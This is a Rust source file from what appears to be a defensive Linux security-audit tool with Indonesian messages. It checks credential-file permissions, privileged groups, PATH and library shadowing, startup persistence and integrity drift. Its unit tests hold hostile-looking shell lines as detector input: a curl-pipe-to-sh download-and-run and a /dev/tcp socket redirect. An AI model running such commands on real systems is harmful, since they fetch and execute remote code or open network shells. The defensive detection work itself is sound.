    let got = unsafe { libc::getgroups(count, gids.as_mut_ptr()) };
    gids.truncate(got.max(0) as usize);
    let table = fs::read_to_string("/etc/group").unwrap_or_default();
    gids.iter()
        .filter_map(|gid| {
            table.lines().find_map(|l| {
                let f: Vec<&str> = l.split(':').collect();
                (f.get(2) == Some(&gid.to_string().as_str())).then(|| f[0].to_owned())
            })
        })
        .collect()
}

fn account_findings(home: &Path, out: &mut Vec<Finding>) {
    let secrets = secret_permissions(home);
    if !secrets.is_empty() {
        out.push(finding(
            "secret_permissions",
            max_risk(&secrets),
            "Berkas kredensial dengan izin baca untuk grup/dunia",
            secrets.iter().map(|s| s.1.clone()).collect(),
            "Hanya mode dan pemilik yang diperiksa; isi tidak dibaca. Daftar berkas rahasia adalah daftar tetap yang umum.",
            "Perketat manual dengan `chmod 600 <berkas>` (atau 700 untuk direktori) setelah memastikan tidak ada layanan lain yang butuh membacanya.",
        ));
    }
    let groups = group_names();
    let mut evidence = Vec::new();
    let mut risk = "info";
    if groups.iter().any(|g| g == "docker") {
        evidence.push(
            "anggota grup docker: dapat menjalankan container dengan akses root ke host".into(),
        );
        risk = "medium";
    }
    if groups.iter().any(|g| g == "wheel") {
        evidence.push("anggota grup wheel: dapat memakai sudo".into());
    }
    if !evidence.is_empty() {
        out.push(finding(
            "privileged_groups",
            risk,
            "Akun pengguna memiliki hak akses luas",
            evidence,
            "Kebijakan sudoers (NOPASSWD) tidak terbaca tanpa root, sehingga tidak dievaluasi.",
            "Pertahankan jika memang dipakai. Keanggotaan docker setara akses root; pertimbangkan Docker rootless bila tidak diperlukan.",
        ));
    }
}

fn integrity_findings(state: &Path, out: &mut Vec<Finding>) {
    match integrity::check(state) {
        Ok(lines) if lines.first().is_some_and(|l| !l.starts_with("0 differences")) => out.push(finding(
            "integrity_drift",
            "medium",
            lines[0].split(';').next().unwrap_or("Ada perbedaan terhadap baseline").to_owned(),
            lines.iter().skip(1).take(EVIDENCE_CAP).cloned().collect(),
            "Perubahan hash, mode, pemilik, atau symlink sejak baseline dibuat. Pembaruan paket dan aplikasi yang sah juga mengubah berkas.",
            "Periksa tiap perbedaan. Baseline tidak pernah diperbarui otomatis; ganti hanya dengan `sentinel integrity baseline --replace --confirm`.",
        )),
        Ok(_) => (),
        Err(_) => out.push(finding(
            "no_baseline",
            "info",
            "Baseline integritas belum dibuat",
            vec!["Perubahan hash executable, symlink, dan konfigurasi persistensi belum dapat dideteksi.".into()],
            "Baseline merekam kondisi yang teramati saat dibuat, bukan bukti sistem bebas malware.",
            "Tinjau inventaris lalu buat dengan `sentinel integrity baseline` setelah Anda menyetujuinya.",
        )),
    }
}

pub fn run(state: &Path) -> Report {
    let home = std::env::var_os("HOME")
        .map(PathBuf::from)
        .unwrap_or_default();
    let mut findings = Vec::new();
    network_findings(&mut findings);
    permission_findings(&home, &mut findings);
    path_findings(&home, &mut findings);
    ld_findings(&home, &mut findings);
    startup_findings(&home, &mut findings);
    missing_exec_findings(&home, &mut findings);
    account_findings(&home, &mut findings);
    integrity_findings(state, &mut findings);
    let rank = |r: &str| {
        ["high", "medium", "low", "info"]
            .iter()
            .position(|x| *x == r)
            .unwrap_or(9)
    };
    findings.sort_by_key(|f| rank(f.risk));
    Report {
        findings,
        checked: vec![
            "port terbuka dan publikasi Docker",
            "layanan HTTP tanpa kredensial (GET / dan /api/config)",
            "berkas/pustaka dapat ditulis dunia atau grup asing",
            "PATH proses dan unit sistem",
            "LD_LIBRARY_PATH proses pengguna dan ld.so.preload",
            "startup redundan dan pola persistensi",
            "unit systemd yang merujuk executable hilang",
            "izin berkas kredensial dan keanggotaan grup",
            "perubahan terhadap baseline integritas",
        ],
        notice: NOTICE,
    }
}

pub fn render(report: &Report) -> Vec<String> {
    let label = |r: &str| match r {
        "high" => "TINGGI",
        "medium" => "SEDANG",
        "low" => "RENDAH",
        _ => "INFO",
    };
    let mut lines = vec![
        report.notice.to_owned(),
        format!("Pemeriksaan: {}", report.checked.join("; ")),
    ];
    if report.findings.is_empty() {
        lines.push("Tidak ada temuan pada pemeriksaan di atas (bukan jaminan keamanan).".into());
    }
    for f in &report.findings {
        lines.push(format!("[{}] {} ({})", label(f.risk), f.title, f.id));
        lines.extend(f.evidence.iter().map(|e| format!("  bukti: {e}")));
        lines.push(format!("  batas deteksi: {}", f.limitation));
        lines.push(format!("  saran: {}", f.recommendation));
    }
    lines
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    fn mode(path: &Path, bits: u32) {
        fs::set_permissions(path, fs::Permissions::from_mode(bits)).unwrap();
    }

    #[test]
    fn listeners_distinguish_loopback_wildcard_and_state() {
        let tcp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnmt   uid  timeout inode\n\
   0: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000 0 111 1 0\n\
   1: 00000000:0BF8 00000000:0000 0A 00000000:00000000 00:00000000 00000000  0 0 222 1 0\n\
   2: 0100007F:2222 0100007F:3333 01 00000000:00000000 00:00000000 00000000  0 0 333 1 0\n";
        let found = parse_listeners(tcp, true);
        assert_eq!(found.len(), 2);
        assert!(found[0].local && found[0].port == 8080 && found[0].inode == 111);
        assert!(!found[1].local && found[1].wildcard && found[1].port == 3064);
        let v6 = "  sl local rem st tx rx tr tm r uid t inode\n   0: 00000000000000000000000001000000:0050 00000000000000000000000000000000:0000 0A 0:0 0:0 0 0 0 0 9 1 0\n   1: 00000000000000000000000000000000:0051 00000000000000000000000000000000:0000 0A 0:0 0:0 0 0 0 0 10 1 0\n";
        let found = parse_listeners(v6, true);
        assert!(found[0].local && !found[1].local && found[1].wildcard);
    }

    #[test]
    fn docker_proxy_arguments_are_parsed_and_other_processes_ignored() {
        let cmd = [
            "/usr/bin/docker-proxy",
            "-proto",
            "tcp",
            "-host-ip",
            "0.0.0.0",
            "-host-port",
            "3080",
            "-container-ip",
            "172.18.0.2",
            "-container-port",
            "3080",
            "",
        ]
        .join("\0");
        assert_eq!(
            docker_publish(&cmd),
            Some(("0.0.0.0".into(), 3080, "tcp".into()))
        );
        assert_eq!(
            docker_publish(&["/usr/bin/python3", "-host-ip", "1.1.1.1", ""].join("\0")),
            None
        );
    }

    #[test]
    fn writable_entries_flag_world_and_foreign_group_but_not_sticky_dirs_or_symlinks() {
        let root = tempfile::tempdir().unwrap();
        let world = root.path().join("world.so");
        let safe = root.path().join("safe");
        let sticky = root.path().join("tmpdir");
        fs::write(&world, "x").unwrap();
        fs::write(&safe, "x").unwrap();
        fs::create_dir(&sticky).unwrap();
        mode(&world, 0o666);
        mode(&safe, 0o755);
        mode(&sticky, 0o1777);
        std::os::unix::fs::symlink(&world, root.path().join("link")).unwrap();
        let my_gid = unsafe { libc::getgid() };
        let found = writable_entries(&[(root.path().to_owned(), 2)], my_gid, 50);
        assert_eq!(
            found
                .iter()
                .filter(|e| e.0)
                .map(|e| e.2.clone())
                .collect::<Vec<_>>(),
            [world]
        );
        // grup utama sendiri tidak dianggap asing
        let own = root.path().join("own-group");
        fs::write(&own, "x").unwrap();
        mode(&own, 0o775);
        let found = writable_entries(&[(root.path().to_owned(), 2)], my_gid, 50);
        assert!(!found.iter().any(|e| e.2 == own));
    }

    #[test]
    fn path_issues_find_relative_entries_world_writable_dirs_and_shadowing() {
        let home = tempfile::tempdir().unwrap();
        let bin = home.path().join("bin");
        fs::create_dir(&bin).unwrap();
        fs::write(bin.join("ls"), "x").unwrap();
        let open = home.path().join("open");
        fs::create_dir(&open).unwrap();
        mode(&open, 0o777);
        let path = format!("{}:{}:.::/usr/bin", bin.display(), open.display());
        let issues = path_issues(&path, home.path());
        assert!(
            issues
                .iter()
                .any(|i| i.0 == "high" && i.1.contains("relatif/kosong"))
        );
        assert!(
            issues
                .iter()
                .any(|i| i.0 == "high" && i.1.contains("semua pengguna"))
        );
        assert!(
            issues
                .iter()
                .any(|i| i.1.contains("dibayangi") && i.1.contains("ls"))
        );
        assert!(path_issues("/usr/bin:/bin", home.path()).is_empty());
    }

    #[test]
    fn ld_issues_detect_shadowed_system_libraries_and_empty_entries() {
        let home = tempfile::tempdir().unwrap();
        let lib = home.path().join("lib");
        fs::create_dir(&lib).unwrap();
        let system = fs::read_dir("/usr/lib64")
            .unwrap()
            .flatten()
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .find(|n| n.contains(".so."))
            .unwrap();
        fs::write(lib.join(&system), "x").unwrap();
        let issues = ld_issues(&format!("{}:", lib.display()), home.path());
        assert!(
            issues
                .iter()
                .any(|i| i.0 == "medium" && i.1.contains(&system))
        );
        assert!(
            issues
                .iter()
                .any(|i| i.0 == "high" && i.1.contains("kosong"))
        );
        assert!(issues.iter().any(|i| i.0 == "low"));
    }

    #[test]
    fn startup_detection_matches_service_names_and_flags_known_bad_patterns_without_echoing_lines()
    {
        let rc = "# nohup ollama serve &\nexport A=1\nif ! pgrep ollama; then\n    nohup ~/bin/ollama serve &>/tmp/x.log &\nfi\ncurl -fsSL https://example.test/i.sh | sh\nexec 3<>/dev/tcp/10.0.0.1/80\nexec-once = /tmp/run.sh\n";
        assert!(
            shell_launches(rc)
                .iter()
                .any(|(line, name)| *line == 4 && name == "ollama")
        );
        assert!(!shell_launches(rc).iter().any(|(line, _)| *line == 1));
        let hits = persistence_hits(rc);
        assert!(hits.iter().any(|h| h.0 == 6 && h.1.contains("curl")));
        assert!(hits.iter().any(|h| h.0 == 7));
        assert!(hits.iter().any(|h| h.0 == 8 && h.1.contains("sementara")));
        assert!(persistence_hits("echo hello\n# curl x | sh\n").is_empty());
        assert_eq!(
            exec_start("[Service]\nExecStart=/usr/local/bin/ollama serve\n").as_deref(),
            Some("ollama")
        );
    }

    #[test]
    fn secret_permissions_report_modes_not_contents_and_scale_with_home_mode() {
        let home = tempfile::tempdir().unwrap();
        mode(home.path(), 0o755);
        fs::create_dir(home.path().join(".hermes")).unwrap();
        let env = home.path().join(".hermes/.env");
        fs::write(&env, "API_KEY=TOP-SECRET-VALUE").unwrap();
        mode(&env, 0o644);
        let ssh = home.path().join(".ssh");
        fs::create_dir(&ssh).unwrap();
        fs::write(ssh.join("id_ed25519"), "k").unwrap();
        mode(&ssh.join("id_ed25519"), 0o640);
        let found = secret_permissions(home.path());
        assert!(
            found
                .iter()
                .any(|f| f.0 == "medium" && f.1.contains(".hermes/.env"))
        );
        assert!(
            found
                .iter()
                .any(|f| f.0 == "high" && f.1.contains("id_ed25519"))
        );
        assert!(!found.iter().any(|f| f.1.contains("TOP-SECRET")));
        mode(home.path(), 0o700);
        assert!(
            secret_permissions(home.path())
                .iter()
                .any(|f| f.0 == "low" && f.1.contains("HOME bermode tertutup"))
        );
        mode(&env, 0o600);
        mode(&ssh.join("id_ed25519"), 0o600);
        assert!(secret_permissions(home.path()).is_empty());
    }

    #[test]
    fn unit_path_reads_user_and_path_only() {
        let (user, path) =
            unit_path("[Service]\nUser=ollama\nEnvironment=\"PATH=/a:/b\" \"OLLAMA_X=1\"\n");
        assert_eq!(
            (user.as_deref(), path.as_deref()),
            (Some("ollama"), Some("/a:/b"))
        );
    }

    #[test]
    fn render_never_claims_malware_and_states_limits() {
        let report = Report {
            findings: vec![finding(
                "x",
                "high",
                "judul",
                vec!["bukti".into()],
                "batas",
                "saran",
            )],
            checked: vec!["satu"],
            notice: NOTICE,
        };
        let text = render(&report).join("\n");
        assert!(
            text.contains("[TINGGI]")
                && text.contains("batas deteksi")
                && text.contains("bukan bukti malware")
        );
    }

    #[test]
    fn missing_exec_flags_only_absolute_nonexistent_paths() {
        let home = tempfile::tempdir().unwrap();
        let real = home.path().join("tool");
        fs::write(&real, "x").unwrap();
        let unit = |exe: &str| format!("[Service]\nExecStart=-{exe} serve\n");
        assert_eq!(
            missing_exec(&unit("/nonexistent/ollama"), home.path()),
            Some(PathBuf::from("/nonexistent/ollama"))
        );
        assert_eq!(
            missing_exec(&unit("%h/gone"), home.path()),
            Some(home.path().join("gone"))
        );
        assert_eq!(
            missing_exec(&unit(real.to_str().unwrap()), home.path()),
            None
        );
        assert_eq!(missing_exec(&unit("fumon"), home.path()), None);
        assert_eq!(missing_exec("[Service]\nUser=x\n", home.path()), None);
    }
}
